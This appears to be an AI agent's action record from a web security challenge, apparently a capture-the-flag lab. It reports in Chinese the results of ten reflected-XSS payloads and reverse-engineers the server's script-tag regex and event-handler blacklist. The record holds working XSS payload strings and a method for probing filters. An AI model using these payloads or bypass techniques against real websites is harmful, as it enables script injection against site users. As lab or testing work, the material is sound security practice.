# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 1-3-3 扩展向量探测结论\n\n### 10个新向量测试结果\n\n| # | Payload(缩) | 状态 | 大小 | 反射表现 | 结论 |\n|---|---|---|---|---|---|\n| 1 | `\u003cvideo\u003e\u003csource onerror=alert('XSS')\u003e` | 200 | 918 | 默认页无反射 | 整体拒绝 |\n| 2 | `\u003caudio onloadedmetadata=alert('XSS')\u003e` | 200 | 918 | 默认页无反射 | 整体拒绝 |\n| 3 | `\u003cobject data=data:...\u003e...` | 200 | 909 | 仅`\u003e`反射 | 含script子串标签被删 |\n| 4 | `\u003cembed src=data:...\u003e` | 200 | 909 | 仅`\u003e`反射 | 同上 |\n| 5 | `\u003cstyle\u003e@keyframes x{}\u003c/style\u003e\u003cdiv ... onanimationend=alert('XSS')\u003e` | 200 | 922 | 仅`@keyframes x{}`反射 | 标签删除事件拒绝 |\n| 6 | `\u003c/form\u003e\u003cinput autofocus onfocus=alert('XSS')\u003e` | 200 | 918 | 默认页无反射 | 整体拒绝 |\n| 7 | `\u003cform\u003e\u003cbutton formaction=javascript:alert('XSS')\u003ex\u003c/button\u003e\u003c/form\u003e` | 200 | 909 | 仅`x`反射 | 标签删除 |\n| 8 | `\u003cvideo autoplay onplay=alert('XSS')\u003e` | 200 | 918 | 默认页无反射 | 整体拒绝 |\n| 9 | `\u003caudio src=x onerror=alert('XSS')\u003e` | 200 | 918 | 默认页无反射 | 整体拒绝 |\n| 10 | `\u003cdiv onpointerover=alert('XSS')\u003ex\u003c/div\u003e` | 200 | 909 | 仅`x`反射 | 标签删除事件拒绝 |\n\n### 修正后的过滤模型\n\n1. **正则删除**：`re.sub(r'\u003c[^\u003e]*script[^\u003e]*\u003e', '', input)` — 删除含\"script\"子串的标签（解释#3#4 base64中PHNjcmlwdD5解码含\"script\"导致标签被删，`\u003e`残留反射）\n2. **事件处理器黑名单**：含`onerror=`/`onload=`/`onfocus=`/`onplay=`/`onpointerover=`/`ontoggle=`/`onchange=`/`onstart=`/`onloadedmetadata=`/`ontoggle=`的输入 → 整体拒绝返回默认页（解释#1#2#6#8#9无反射）\n3. **标签+事件混合处理**：若标签可被正则删除且事件不在黑名单 → 标签删除、事件属性丢失、仅inner text反射（解释#5#7#10）\n4. **通过路径**：`\u003cbody onload=alert('XSS')\u003e` 反射但浏览器忽略嵌套body；`\" onmouseover=\"alert('XSS')\"` 反射但上下文为文本节点非属性\n\n### 关键发现\n- 过滤是**三层防御**：script标签正则删除 + 事件处理器黑名单整体拒绝 + 危险标签名黑名单整体拒绝\n- 从1-3-2和1-3-3共25个payload综合看，**不存在**既通过服务端过滤又能在浏览器中执行的反射型XSS向量\n- `\u003cbody onload\u003e`是唯一反射完整标签结构，但HTML5规范忽略文档中间的body标签\n- 下一步应使用浏览器验证`\u003cbody onload\u003e`是否确实不执行，并探索非反射路径（DOM型、mXSS、或题目特定的flag获取机制）","identifier":"ext_vector_evidence","next_movements":[{"id":"ext_vector_probe","op":"done"}]}
```

